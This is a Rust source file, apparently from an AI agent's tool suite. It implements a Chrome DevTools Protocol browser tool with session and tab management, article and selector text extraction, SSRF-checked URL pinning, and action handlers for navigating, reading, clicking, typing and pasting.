            format!("--remote-debugging-port={port}"),
            format!("--user-data-dir={}", profile.display()),
            "--remote-allow-origins=*".into(),
            "--no-first-run".into(),
            "--no-default-browser-check".into(),
            format!("--window-size={}", random_window_size()),
            format!("--user-agent={REALISTIC_UA}"),
            "about:blank".into(),
        ];

        let reg = ProcessRegistry::global();
        let job = reg
            .start_with(&SpawnOptions {
                command: chrome_bin.to_string_lossy().into_owned(),
                args: args.clone(),
                cwd: None,
                env: vec![],
                source: "browser".into(),
            })
            .await?;
        info!(
            "Spawning managed Chrome for CDP (job {}): {} {}",
            job.id,
            chrome_bin.display(),
            args.join(" ")
        );

        let connected = async {
            Self::wait_for_cdp_ready(port, &job.id).await?;
            CdpSession::connect(port).await
        }
        .await;

        match connected {
            Ok(session) => {
                session.set_managed_job(Some(job.id));
                Ok(Arc::new(session))
            }
            Err(e) => {
                // Don't leave a half-started Chrome running.
                let _ = reg.kill(&job.id).await;
                Err(e)
            }
        }
    }

    async fn get_or_init(
        &self,
        port: u16,
        cdp_profile_dir: &str,
        tab_selector: Option<&str>,
    ) -> Result<Arc<CdpSession>> {
        let tab_sel = tab_selector.map(str::trim).filter(|s| !s.is_empty());
        let mut guard = self.session.lock().await;

        if let Some(ref existing) = *guard {
            let alive = existing.is_alive().await;
            if alive {
                match list_page_targets(port).await {
                    Ok(pages) if !pages.is_empty() => {
                        let desired = resolve_page_target(&pages, tab_sel)?;
                        if desired.id == existing.target_id {
                            return Ok(Arc::clone(existing));
                        }
                        info!(
                            "Switching CDP session from tab '{}' to '{}'",
                            existing.target_id, desired.id
                        );
                        let next = CdpSession::connect_target(desired).await?;
                        next.set_managed_job(existing.take_managed_job());
                        let next = Arc::new(next);
                        *guard = Some(Arc::clone(&next));
                        return Ok(next);
                    }
                    Ok(_) if tab_sel.is_some() => {
                        bail!("No 'page' target found in CDP target list. Is a tab open?");
                    }
                    Err(e) if tab_sel.is_some() => {
                        return Err(e);
                    }
                    Ok(_) | Err(_) => {
                        return Ok(Arc::clone(existing));
                    }
                }
            }
            warn!("Existing browser session is stale; reconnecting...");
            if let Some(stale) = guard.take() {
                let _ = stale.close().await;
            }
        }

        let session = Self::connect_cdp(port, cdp_profile_dir).await?;
        // Store immediately so a managed Chrome process is never leaked if tab switching fails.
        *guard = Some(Arc::clone(&session));

        if let Some(sel) = tab_sel {
            let pages = list_page_targets(port).await?;
            let desired = resolve_page_target(&pages, Some(sel))?;
            if desired.id != session.target_id {
                let next = CdpSession::connect_target(desired).await?;
                next.set_managed_job(session.take_managed_job());
                let next = Arc::new(next);
                *guard = Some(Arc::clone(&next));
                return Ok(next);
            }
        }

        Ok(session)
    }

    pub async fn status(&self) -> String {
        let guard = self.session.lock().await;
        let Some(ref session) = *guard else {
            return "Browser status: inactive (no open session).".into();
        };
        let url = session.current_url().await.unwrap_or_default();
        let title = session.title().await.unwrap_or_default();
        let label = session.label();
        format!("Browser status: active ({label})\nURL: {url}\nTitle: {title}")
    }

    pub async fn close(&self) -> Result<String> {
        let existing = self.session.lock().await.take();
        match existing {
            Some(session) => {
                let _ = session.close().await;
                Ok("Browser session closed.".into())
            }
            None => Ok("No active browser session.".into()),
        }
    }

    /// Called by `CoreEngine::run` on shutdown.
    pub async fn shutdown(&self) {
        if let Some(session) = self.session.lock().await.take() {
            info!("Shutting down active browser session...");
            let _ = session.close().await;
        }
    }
}

/// Returns `true` if the script contains a *top-level* `return` statement.
///
/// A `return` only counts as top-level when it is **not** nested inside a
/// function body (a `function (...) { ... }`, `function { ... }`, or
/// `=> { ... }` body). This correctly ignores `return`s that belong to an
/// inner callback (for example
/// `[1,2,3].map(function (x) { return x * 2; })`), which would otherwise
/// suppress the required top-level `return` and make the whole expression
/// evaluate to `undefined` (serialised as `null`).
///
/// A `return` inside a *plain* block is still top-level, e.g.
/// `if (x) { return 1; }` or `{ return 'a'; }`.
///
/// String literals, template literals, and line/block comments are skipped,
/// so the substring "return" (e.g. inside a CSS selector such as
/// `.return-btn`) never triggers a false positive.
fn has_return_statement(script: &str) -> bool {
    let chars: Vec<char> = script.chars().collect();
    let n = chars.len();
    let is_ident = |ch: char| ch.is_ascii_alphanumeric() || ch == '_';

    let mut i = 0;
    let mut paren_depth: i32 = 0;
    let mut brace_stack: Vec<bool> = Vec::new(); // true = function body
    let mut fn_awaiting_paren = false; // saw `function`; a param-list `(` may follow
    let mut fn_param_depth: Option<i32> = None; // open depth of a function param list
    let mut next_brace_is_fn = false; // the next `{` opens a function body

    while i < n {
        let c = chars[i];

        // Line comment: skip to the end of the line.
        if c == '/' && i + 1 < n && chars[i + 1] == '/' {
            while i < n && chars[i] != '\n' {
                i += 1;
            }
            continue;
        }
        // Block comment: skip to the closing `*/`.
        if c == '/' && i + 1 < n && chars[i + 1] == '*' {
            i += 2;
            while i + 1 < n && !(chars[i] == '*' && chars[i + 1] == '/') {
                i += 1;
            }
            i += 2; // consume the closing `*/` (or run off the end)
            continue;
        }
        // String / template literal: skip to the matching (unescaped) quote.
        if c == '"' || c == '\'' || c == '`' {
            let quote = c;
            i += 1;
            while i < n && chars[i] != quote {
                if chars[i] == '\\' {
                    i += 1; // skip the escaped character
                }
                i += 1;
            }
            i += 1; // skip the closing quote (or run off the end)
            continue;
        }
        if c.is_whitespace() {
            i += 1;
            continue;
        }

        // `function` keyword (whole word).
        if c == 'f'
            && chars[i..]
                .iter()
                .collect::<String>()
                .starts_with("function")
            && chars.get(i + 8).map(|ch| !is_ident(*ch)).unwrap_or(true)
        {
            fn_awaiting_paren = true;
            next_brace_is_fn = true; // covers a paramless `function { ... }`
            i += 8;
            continue;
        }

        // Arrow `=>` (a `=` immediately followed by `>`).
        if c == '=' && i + 1 < n && chars[i + 1] == '>' {
            next_brace_is_fn = true;
            i += 2;
            continue;
        }

        match c {
            '(' => {
                paren_depth += 1;
                if fn_awaiting_paren {
                    fn_param_depth = Some(paren_depth);
                    fn_awaiting_paren = false;
                }
                i += 1;
            }
            ')' => {
                paren_depth -= 1;
                if matches!(fn_param_depth, Some(d) if paren_depth == d - 1) {
                    next_brace_is_fn = true;
                    fn_param_depth = None;
                }
                i += 1;
            }
            '{' => {
                brace_stack.push(next_brace_is_fn);
                next_brace_is_fn = false;
                fn_awaiting_paren = false;
                i += 1;
            }
            '}' => {
                brace_stack.pop();
                i += 1;
            }
            'r' if paren_depth == 0 => {
                let is_word = chars.get(i + 6).map(|ch| !is_ident(*ch)).unwrap_or(true);
                if chars[i..].iter().collect::<String>().starts_with("return") && is_word {
                    // A top-level `return` unless we are nested inside a
                    // function body (a callback), in which case it is not the
                    // top-level return the driver needs.
                    if !brace_stack.iter().any(|&b| b) {
                        return true;
                    }
                }
                i += 1;
            }
            _ => {
                // Any other token ends a pending `function`/`=>` body.
                fn_awaiting_paren = false;
                next_brace_is_fn = false;
                i += 1;
            }
        }
    }

    false
}

/// Pure formatting of a selector-failure diagnostic, given an already-fetched
/// interactive-element menu. Split out from the async `selector_error` helper so
/// the wording (invalid-vs-missing, menu presence) is unit-testable without a
/// live browser session. `elements` is `None` only when enumeration itself
/// failed (a page that genuinely has no interactive elements is an empty list).
fn format_selector_error(
    sel: &str,
    invalid: bool,
    detail: Option<&str>,
    waited_secs: Option<u64>,
    elements: Option<&[serde_json::Value]>,
) -> String {
    let el_list = match elements {
        Some(list) => serde_json::to_string_pretty(list)
            .unwrap_or_else(|_| "(unable to enumerate elements)".into()),
        None => "(unable to enumerate elements — the page may be restricted)".into(),
    };

    let head = if invalid {
        let d = detail.unwrap_or("unparseable selector");
        format!(
            "Invalid CSS selector '{sel}': {d}.\n\
             Tip: check selector syntax — e.g. attribute values with spaces must be quoted ([value=\"ok\"]).\n\n"
        )
    } else {
        let waited = waited_secs
            .map(|s| format!(" within {s}s"))
            .unwrap_or_default();
        format!("Element '{sel}' not found{waited}.\n\n")
    };

    format!("{head}Available interactive elements (first 15):\n{el_list}")
}

fn ax_id(val: &serde_json::Value) -> Option<String> {
    val.as_str()
        .map(str::to_owned)
        .or_else(|| val.as_i64().map(|n| n.to_string()))
        .or_else(|| val.as_u64().map(|n| n.to_string()))
}

fn format_ax_tree(nodes: &[serde_json::Value]) -> String {
    let by_id: HashMap<String, &serde_json::Value> = nodes
        .iter()
        .filter_map(|n| Some((ax_id(n.get("nodeId")?)?, n)))
        .collect();

    let Some(root_id) = find_ax_root(nodes, &by_id) else {
        return "(empty accessibility tree)".into();
    };

    let mut out = String::new();
    let mut rendered = 0;
    let truncated = render_ax_node(
        &root_id,
        &by_id,
        0,
        &mut out,
        &mut rendered,
        MAX_AX_TREE_LINES,
    );
    if out.is_empty() {
        return "(empty accessibility tree)".into();
    }
    if truncated {
        let _ = writeln!(out, "… (truncated after {MAX_AX_TREE_LINES} lines)");
    }
    out
}

/// Locate the root node: the first node with no `parentId` (or one that does
/// not reference an existing node), falling back to the first node — Chrome
/// emits `getFullAXTree` results in depth-first order with the root first.
fn find_ax_root(
    nodes: &[serde_json::Value],
    by_id: &HashMap<String, &serde_json::Value>,
) -> Option<String> {
    let root = nodes.iter().find_map(|n| {
        let id = ax_id(n.get("nodeId")?)?;
        let is_root = match n.get("parentId").and_then(ax_id) {
            None => true,
            Some(parent) => !by_id.contains_key(&parent),
        };
        is_root.then_some(id)
    });
    root.or_else(|| nodes.first().and_then(|n| n.get("nodeId")).and_then(ax_id))
}

/// Render a subtree, returning `true` once `max_lines` lines have been
/// rendered so callers can stop early.
fn render_ax_node(
    id: &str,
    by_id: &HashMap<String, &serde_json::Value>,
    depth: usize,
    out: &mut String,
    rendered: &mut usize,
    max_lines: usize,
) -> bool {
    let Some(node) = by_id.get(id) else {
        return false;
    };

    let ignored = node
        .get("ignored")
        .and_then(|v| v.as_bool())
        .unwrap_or(false);
    let role = node
        .pointer("/role/value")
        .and_then(|v| v.as_str())
        .unwrap_or("");
    let name = node
        .pointer("/name/value")
        .and_then(|v| v.as_str())
        .unwrap_or("")
        .trim();
    let value = node
        .pointer("/value/value")
        .and_then(|v| v.as_str())
        .unwrap_or("")
        .trim();

    let skip_self = ignored || matches!(role, "" | "none" | "generic" | "InlineTextBox");
    let next_depth = if skip_self {
        depth
    } else {
        if *rendered >= max_lines {
            return true;
        }
        *rendered += 1;
        let indent = "  ".repeat(depth);
        let _ = write!(out, "{indent}[{role}]");
        if !name.is_empty() {
            let _ = write!(out, " {name:?}");
        }
        if !value.is_empty() && value != name {
            let _ = write!(out, " value={value:?}");
        }
        if let Some(props) = node.get("properties").and_then(|v| v.as_array()) {
            for prop in props {
                let p_name = prop.get("name").and_then(|v| v.as_str()).unwrap_or("");
                let p_val = prop.pointer("/value/value");
                match (p_name, p_val) {
                    ("focused" | "disabled" | "checked" | "expanded" | "selected", Some(v))
                        if v.as_bool() == Some(true) =>
                    {
                        let _ = write!(out, " ({p_name})");
                    }
                    ("level", Some(v)) if v.as_u64().is_some() => {
                        let _ = write!(out, " level={}", v.as_u64().unwrap());
                    }
                    _ => {}
                }
            }
        }
        out.push('\n');
        depth + 1
    };

    if let Some(children) = node.get("childIds").and_then(|v| v.as_array()) {
        for child_id in children.iter().filter_map(ax_id) {
            if render_ax_node(&child_id, by_id, next_depth, out, rendered, max_lines) {
                return true;
            }
        }
    }
    false
}

/// Extract structured data (inner text, all attributes, and a resolved
/// `href`) from every element matching `selector` in an HTML `source`.
///
/// This is the CSS-selector extraction engine behind the `extract` action.
/// It parses the rendered HTML once with `scraper` and returns a JSON object:
/// `{ selector, count, truncated, items: [{ text, attrs, href }] }`.
fn extract_from_html(source: &str, selector: &str) -> Result<serde_json::Value> {
    let document = Html::parse_document(source);
    let sel = Selector::parse(selector)
        .map_err(|e| anyhow::anyhow!("Invalid CSS selector '{selector}': {e}"))?;
    let anchor_sel = Selector::parse("a[href]").expect("'a[href]' is a valid CSS selector");

    let matches: Vec<ElementRef> = document.select(&sel).collect();
    let truncated = matches.len() > MAX_EXTRACT_ELEMENTS;

    let items: Vec<serde_json::Value> = matches
        .iter()
        .take(MAX_EXTRACT_ELEMENTS)
        .map(|element| {
            let text: String = element.text().collect();
            let attrs: serde_json::Map<String, serde_json::Value> = element
                .value()
                .attrs
                .iter()
                .map(|(name, value)| {
                    (
                        name.local.to_string(),
                        serde_json::Value::String(value.to_string()),
                    )
                })
                .collect();
            let href = element.attr("href").map(str::to_owned).or_else(|| {
                element
                    .select(&anchor_sel)
                    .next()
                    .and_then(|a| a.attr("href").map(str::to_owned))
            });
            serde_json::json!({
                "text": text.trim(),
                "attrs": attrs,
                "href": href,
            })
        })
        .collect();

    Ok(serde_json::json!({
        "selector": selector,
        "count": items.len(),
        "truncated": truncated,
        "items": items,
    }))
}

fn is_noise_element(el: &scraper::node::Element) -> bool {
    if matches!(
        el.name(),
        "script"
            | "style"
            | "noscript"
            | "nav"
            | "header"
            | "footer"
            | "aside"
            | "svg"
            | "iframe"
            | "template"
    ) {
        return true;
    }
    el.attr("aria-hidden")
        .is_some_and(|v| v.eq_ignore_ascii_case("true"))
}

fn is_block_tag(tag: &str) -> bool {
    matches!(
        tag,
        "p" | "div"
            | "section"
            | "article"
            | "main"
            | "li"
            | "ul"
            | "ol"
            | "h1"
            | "h2"
            | "h3"
            | "h4"
            | "h5"
            | "h6"
            | "blockquote"
            | "pre"
            | "tr"
            | "dt"
            | "dd"
            | "figure"
            | "figcaption"
    )
}

fn collect_clean_text(element: ElementRef<'_>, out: &mut String) {
    for child in element.children() {
        match child.value() {
            Node::Element(el) => {
                if is_noise_element(el) {
                    continue;
                }
                if el.name() == "br" {
                    out.push('\n');
                    continue;
                }
                let block = is_block_tag(el.name());
                if block && !out.ends_with('\n') && !out.is_empty() {
                    out.push('\n');
                }
                if let Some(child_el) = ElementRef::wrap(child) {
                    collect_clean_text(child_el, out);
                }
                if block && !out.ends_with('\n') {
                    out.push('\n');
                }
            }
            Node::Text(text) => {
                out.push_str(&text.text);
            }
            _ => {}
        }
    }
}

fn normalize_captured_text(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len());
    let mut consecutive_blank = 0usize;
    for line in raw.lines() {
        let trimmed = line.split_whitespace().collect::<Vec<_>>().join(" ");
        if trimmed.is_empty() {
            if !out.is_empty() && consecutive_blank == 0 {
                out.push('\n');
                consecutive_blank += 1;
            }
        } else {
            if !out.is_empty() {
                out.push('\n');
            }
            out.push_str(&trimmed);
            consecutive_blank = 0;
        }
    }
    out
}

/// Extracts clean, readable main-content text from an HTML document.
///
/// Prefers `<article>`, `<main>`, or `[role="main"]` when present and
/// non-trivial, falling back to `<body>`. Strips boilerplate elements
/// (`nav`, `header`, `footer`, `aside`, `script`, `style`, etc.) and collapses
/// excessive whitespace.
fn extract_clean_article(html: &str) -> String {
    let document = Html::parse_document(html);
    for candidate_sel in ["article", "main", "[role=\"main\"]"] {
        if let Ok(sel) = Selector::parse(candidate_sel) {
            let mut best = String::new();
            for el in document.select(&sel) {
                let mut buf = String::new();
                collect_clean_text(el, &mut buf);
                let cleaned = normalize_captured_text(&buf);
                if cleaned.len() > best.len() {
                    best = cleaned;
                }
            }
            if best.len() >= 40 {
                return best;
            }
        }
    }

    if let Ok(body_sel) = Selector::parse("body")
        && let Some(body) = document.select(&body_sel).next()
    {
        let mut buf = String::new();
        collect_clean_text(body, &mut buf);
        return normalize_captured_text(&buf);
    }

    let mut buf = String::new();
    collect_clean_text(document.root_element(), &mut buf);
    normalize_captured_text(&buf)
}

pub(crate) async fn capture_page_for_pin(
    config: &crate::config::Config,
    tab_id: Option<&str>,
    mode: Option<CaptureMode>,
    selector: Option<&str>,
) -> Result<(String, String, String, String)> {
    let reg = BrowserRegistry::global();
    let session = reg
        .get_or_init(
            config.browser.cdp_port,
            &config.browser.cdp_user_data_dir,
            tab_id,
        )
        .await?;
    let url = session.current_url().await.unwrap_or_default();
    let title = session.title().await.unwrap_or_default();
    let mode = mode.unwrap_or(CaptureMode::Auto);
    let sel = selector.map(str::trim).filter(|s| !s.is_empty());

    let (captured_kind, body) = if let Some(css) = sel {
        let text = session
            .read_selector_text(css, Duration::from_secs(DEFAULT_WAIT_SECS))
            .await?;
        (format!("selector ({css})"), normalize_captured_text(&text))
    } else {
        match mode {
            CaptureMode::Selection => {
                let selected = session.read_selection().await?;
                if selected.is_empty() {
                    bail!("No text is currently highlighted in the active browser tab.");
                }
                ("selection".to_string(), selected)
            }
            CaptureMode::Article => {
                let html = session.get_outer_html().await?;
                ("article".to_string(), extract_clean_article(&html))
            }
            CaptureMode::Full => {
                let text = session.read_page_text().await?;
                ("full".to_string(), text.trim().to_string())
            }
            CaptureMode::Auto => {
                let selected = session.read_selection().await.unwrap_or_default();
                if !selected.is_empty() {
                    ("selection".to_string(), selected)
                } else {
                    let html = session.get_outer_html().await?;
                    ("article".to_string(), extract_clean_article(&html))
                }
            }
        }
    };

    let display_title = if title.trim().is_empty() {
        url.clone()
    } else {
        title.trim().to_string()
    };

    Ok((url, display_title, captured_kind, body))
}

const MAX_URL_PIN_FETCH_BYTES: usize = 2 * 1024 * 1024;
const MAX_URL_PIN_REDIRECTS: usize = 5;

fn is_binary_content_type(content_type: &str) -> bool {
    let media_type = content_type
        .split(';')
        .next()
        .unwrap_or("")
        .trim()
        .to_ascii_lowercase();
    ["image/", "audio/", "video/", "font/"]
        .iter()
        .any(|p| media_type.starts_with(p))
        || matches!(
            media_type.as_str(),
            "application/octet-stream"
                | "application/pdf"
                | "application/zip"
                | "application/gzip"
                | "application/x-tar"
                | "application/wasm"
        )
}

fn extract_html_title(html: &str) -> Option<String> {
    let doc = Html::parse_document(html);
    let sel = Selector::parse("title").ok()?;
    let title = doc
        .select(&sel)
        .next()?
        .text()
        .collect::<String>()
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ");
    (!title.is_empty()).then_some(title)
}

fn extract_selector_text_from_html(html: &str, css: &str) -> Result<String> {
    let doc = Html::parse_document(html);
    let sel = Selector::parse(css)
        .map_err(|e| anyhow::anyhow!("Invalid CSS selector '{css}': {e}"))?;
    let mut out = String::new();
    for el in doc.select(&sel) {
        if !out.is_empty() {
            out.push('\n');
        }
        collect_clean_text(el, &mut out);
    }
    let cleaned = normalize_captured_text(&out);
    if cleaned.is_empty() {
        bail!("Selector '{css}' matched no text on the fetched page.");
    }
    Ok(cleaned)
}

fn extract_full_body_text(html: &str) -> String {
    let doc = Html::parse_document(html);
    let mut buf = String::new();
    if let Ok(body_sel) = Selector::parse("body")
        && let Some(body) = doc.select(&body_sel).next()
    {
        collect_clean_text(body, &mut buf);
    } else {
        collect_clean_text(doc.root_element(), &mut buf);
    }
    normalize_captured_text(&buf)
}

pub(crate) async fn capture_url_for_pin(
    config: &crate::config::Config,
    raw_url: &str,
    mode: Option<CaptureMode>,
    selector: Option<&str>,
) -> Result<(String, String, String, String)> {
    let mode = mode.unwrap_or(CaptureMode::Auto);
    if mode == CaptureMode::Selection && selector.is_none() {
        bail!("Selection mode requires an open browser tab; omit 'selection' or use 'article'/'full' when pinning a URL directly.");
    }

    let policy = SsrfPolicy::from_config(
        config.app.http_allow_private,
        &config.app.http_allowed_cidrs,
    );
    let mut target_url =
        Url::parse(raw_url.trim()).with_context(|| format!("Invalid URL: '{raw_url}'"))?;

    let mut resp = None;
    for _ in 0..=MAX_URL_PIN_REDIRECTS {
        let addrs = validate_public_url(&target_url, &policy).await?;
        let client = build_pinned_client(&target_url, &addrs)?;
        let r = client
            .get(target_url.as_str())
            .send()
            .await
            .with_context(|| format!("Failed to fetch '{target_url}'"))?;

        if r.status().is_redirection() {
            let loc = r
                .headers()
                .get(reqwest::header::LOCATION)
                .and_then(|v| v.to_str().ok())
                .context("Redirect response missing Location header")?;
            target_url = target_url
                .join(loc)
                .with_context(|| format!("Invalid redirect target '{loc}'"))?;
            continue;
        }

        if !r.status().is_success() {
            bail!("HTTP {} while fetching '{target_url}'", r.status());
        }
        resp = Some(r);
        break;
    }

    let resp = resp.ok_or_else(|| {
        anyhow::anyhow!("Too many redirects (>{MAX_URL_PIN_REDIRECTS}) while fetching '{raw_url}'")
    })?;

    let content_type = resp
        .headers()
        .get(reqwest::header::CONTENT_TYPE)
        .and_then(|v| v.to_str().ok())
        .unwrap_or("")
        .to_ascii_lowercase();

    if is_binary_content_type(&content_type) {
        bail!("Refusing to pin binary content-type '{content_type}' from '{target_url}'");
    }

    let mut bytes = Vec::new();
    let mut stream = resp.bytes_stream();
    while let Some(chunk) = stream.next().await {
        let chunk = chunk.with_context(|| format!("Error reading response from '{target_url}'"))?;
        let remaining = MAX_URL_PIN_FETCH_BYTES.saturating_sub(bytes.len());
        if remaining == 0 {
            break;
        }
        let take = chunk.len().min(remaining);
        bytes.extend_from_slice(&chunk[..take]);
        if take < chunk.len() || bytes.len() >= MAX_URL_PIN_FETCH_BYTES {
            break;
        }
    }

    let raw_text = String::from_utf8_lossy(&bytes).into_owned();
    let final_url = target_url.to_string();
    let sel = selector.map(str::trim).filter(|s| !s.is_empty());

    let is_plain = content_type.starts_with("text/plain")
        || content_type.starts_with("text/markdown")
        || content_type.starts_with("application/json");

    if is_plain {
        let trimmed = raw_text.trim().to_string();
        if trimmed.is_empty() {
            bail!("Fetched '{final_url}', but the response body was empty.");
        }
        return Ok((
            final_url.clone(),
            final_url,
            "url (plain)".to_string(),
            trimmed,
        ));
    }

    let title = extract_html_title(&raw_text).unwrap_or_else(|| final_url.clone());
    let (captured_kind, body) = if let Some(css) = sel {
        (
            format!("url selector ({css})"),
            extract_selector_text_from_html(&raw_text, css)?,
        )
    } else if mode == CaptureMode::Full {
        ("url (full)".to_string(), extract_full_body_text(&raw_text))
    } else {
        ("url (article)".to_string(), extract_clean_article(&raw_text))
    };

    if body.trim().is_empty() {
        bail!("Fetched '{final_url}', but no readable text could be extracted.");
    }

    Ok((final_url, title, captured_kind, body))
}

impl AsyncTool for Tool {
    const NAME: &'static str = "browser";
    const DESCRIPTION: &'static str = "Controls a visible Chrome browser via CDP to render JS pages, track and list open tabs, capture highlighted selections or clean main article content, interact with DOM elements, evaluate JavaScript, extract structured data, list interactive elements, paste large text (explicit text, the clipboard, or a generated workspace snapshot) into input, textarea, and contenteditable fields, capture accessibility tree snapshots, and take screenshots. Attaches to a running Chrome on browser.cdp_port (following the active tab unless tab_id is specified), or spawns a visible Chrome instance if none is listening.";
    const SUBACTIONS: &'static [&'static str] = &[
        "goto",
        "read",
        "capture",
        "tabs",
        "click",
        "type",
        "paste",
        "eval",
        "extract",
        "find",
        "screenshot",
        "snapshot",
        "status",
        "close",
    ];
    const PARAM_HINT: &'static str = "<action> [url|selector|mode] [text|source] [key=val]";
    const SHORT_SUMMARY: &'static str = "Control a visible Chrome browser via CDP (navigate, capture, tabs, read, click, type, paste, eval, extract, screenshot, snapshot).";
    type Args = BrowserArgs;

    fn positional_keys(
        token: &str,
        map: &serde_json::Map<String, serde_json::Value>,
    ) -> &'static [&'static str] {
        if !map.contains_key("action") && Self::SUBACTIONS.contains(&token) {
            &["action"]
        } else {
            match map
                .get("action")
                .and_then(serde_json::Value::as_str)
                .unwrap_or("")
            {
                "goto" => &["url", "selector"],
                "read" | "click" => &["selector"],
                "capture" => &["mode", "selector"],
                "type" => &["selector", "text"],
                "paste" => &["selector", "text", "source"],
                "eval" => &["script"],
                "screenshot" => &["selector", "path"],
                _ => &[],
            }
        }
    }

    async fn execute(args: Self::Args, ctx: &ToolContext) -> Result<String> {
        let reg = BrowserRegistry::global();
        let wait_secs = args.wait_secs.unwrap_or(DEFAULT_WAIT_SECS).clamp(1, 60);
        let cdp_port = ctx.config.browser.cdp_port;
        let profile_dir = &ctx.config.browser.cdp_user_data_dir;
        let tab_sel = args.tab_id.as_deref();

        match args.action {
            BrowserAction::Close => reg.close().await,

            BrowserAction::Status => Ok(reg.status().await),

            BrowserAction::Tabs => {
                let pages = list_page_targets(cdp_port).await?;
                if pages.is_empty() {
                    return Ok("No open browser tabs found.".into());
                }
                let attached_id = reg
                    .session
                    .lock()
                    .await
                    .as_ref()
                    .map(|s| s.target_id.clone());
                let mut out = format!("Open browser tabs ({}):\n", pages.len());
                for (idx, p) in pages.iter().enumerate() {
                    let marker = if attached_id.as_deref() == Some(p.id.as_str()) {
                        "*"
                    } else {
                        " "
                    };
                    let title = if p.title.trim().is_empty() {
                        "(untitled)"
                    } else {
                        p.title.trim()
                    };
                    let _ = writeln!(out, "{marker} [{idx}] {title}\n      URL: {}\n      ID:  {}", p.url, p.id);
                }
                Ok(out.trim_end().to_string())
            }

            BrowserAction::Capture => {
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                let url = session.current_url().await.unwrap_or_default();
                let title = session.title().await.unwrap_or_default();
                let mode = args.mode.unwrap_or(CaptureMode::Auto);
                let sel = args
                    .selector
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty());

                let (captured_kind, body) = if let Some(css) = sel {
                    let text = session
                        .read_selector_text(css, Duration::from_secs(wait_secs))
                        .await?;
                    (format!("selector ({css})"), normalize_captured_text(&text))
                } else {
                    match mode {
                        CaptureMode::Selection => {
                            let selected = session.read_selection().await?;
                            if selected.is_empty() {
                                bail!("No text is currently highlighted in the active browser tab.");
                            }
                            ("selection".to_string(), selected)
                        }
                        CaptureMode::Article => {
                            let html = session.get_outer_html().await?;
                            ("article".to_string(), extract_clean_article(&html))
                        }
                        CaptureMode::Full => {
                            let text = session.read_page_text().await?;
                            ("full".to_string(), text.trim().to_string())
                        }
                        CaptureMode::Auto => {
                            let selected = session.read_selection().await.unwrap_or_default();
                            if !selected.is_empty() {
                                ("selection".to_string(), selected)
                            } else {
                                let html = session.get_outer_html().await?;
                                ("article".to_string(), extract_clean_article(&html))
                            }
                        }
                    }
                };

                let display_title = if title.trim().is_empty() {
                    url.as_str()
                } else {
                    title.trim()
                };
                Ok(format!(
                    "[Web Clip: {display_title}]\nURL: {url}\nCaptured: {captured_kind}\n\n{body}"
                ))
            }

            BrowserAction::Goto => {
                let raw_url = args
                    .url
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .context("'url' is required for browser:goto")?;

                let parsed =
                    Url::parse(raw_url).with_context(|| format!("Invalid URL: '{raw_url}'"))?;

                let policy = SsrfPolicy::from_config(
                    ctx.config.app.http_allow_private,
                    &ctx.config.app.http_allowed_cidrs,
                );
                validate_public_url(&parsed, &policy).await?;

                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                session.goto(parsed.as_str()).await?;

                if let Some(sel) = args
                    .selector
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                {
                    session
                        .wait_for_selector(sel, Duration::from_secs(wait_secs))
                        .await?;
                }

                let final_url = session.current_url().await?;
                let title = session.title().await.unwrap_or_default();
                Ok(format!("Navigated to: {final_url}\nTitle: {title}"))
            }

            BrowserAction::Read => {
                sleep(human_delay(200, 600)).await;
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                let sel = args
                    .selector
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty());
                let text = if let Some(s) = sel {
                    session
                        .read_selector_text(s, Duration::from_secs(wait_secs))
                        .await?
                } else {
                    session.read_page_text().await?
                };
                let url = session.current_url().await.unwrap_or_default();
                let title = session.title().await.unwrap_or_default();
                Ok(format!("URL: {url}\nTitle: {title}\n\n{}", text.trim()))
            }

            BrowserAction::Click => {
                sleep(human_delay(200, 600)).await;
                let sel = args
                    .selector
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .context("'selector' is required for browser:click")?;
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                session.click(sel, Duration::from_secs(wait_secs)).await?;
                let url = session.current_url().await.unwrap_or_default();
                Ok(format!("Clicked '{sel}'. Current URL: {url}"))
            }

            BrowserAction::Type => {
                sleep(human_delay(200, 600)).await;
                let sel = args
                    .selector
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .context("'selector' is required for browser:type")?;
                let text = args
                    .text
                    .as_deref()
                    .context("'text' is required for browser:type")?;
                let session = reg.get_or_init(cdp_port, profile_dir, tab_sel).await?;
                session
                    .type_text(sel, text, args.clear, Duration::from_secs(wait_secs))
                    .await?;
                Ok(format!(
                    "Typed {} chars into '{sel}'.",
                    text.chars().count()
                ))
            }

            BrowserAction::Paste => {
                let sel = args
                    .selector
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .context("'selector' is required for browser:paste")?;
                let (text, label) = match (args.text, args.source) {
                    (Some(t), Some(_)) => (
                        t,
                        " [note: 'source' was ignored because 'text' was provided]",
                    ),
                    (Some(t), None) => (t, ""),
                    (None, Some(PasteSource::WorkspaceSnapshot)) => {
                        let ctx_clone = ctx.clone();
                        let snap = tokio::task::spawn_blocking(move || {
                            use super::BlockingTool;
                            super::workspace_snapshot::Tool::execute(
                                super::workspace_snapshot::WorkspaceSnapshotArgs {
                                    tree_only: Some(false),
                                },
                                &ctx_clone,
                            )
                        })
                        .await
                        .map_err(|e| anyhow::anyhow!("Snapshot task panicked: {e}"))??;
                        (snap, " (workspace_snapshot)")
                    }
                    (None, Some(PasteSource::WorkspaceSnapshotTree)) => {
                        let ctx_clone = ctx.clone();
                        let snap = tokio::task::spawn_blocking(move || {
                            use super::BlockingTool;
                            super::workspace_snapshot::Tool::execute(
                                super::workspace_snapshot::WorkspaceSnapshotArgs {
                                    tree_only: Some(true),
                                },
                                &ctx_clone,
                            )
                        })
                        .await
                        .map_err(|e| anyhow::anyhow!("Snapshot task panicked: {e}"))??;
                        (snap, " (workspace_snapshot tree)")
                    }
                    (None, None | Some(PasteSource::Clipboard)) => {
                        let clip = tokio::task::spawn_blocking(
                            crate::attachments::read_text_from_clipboard,
                        )
                        .await
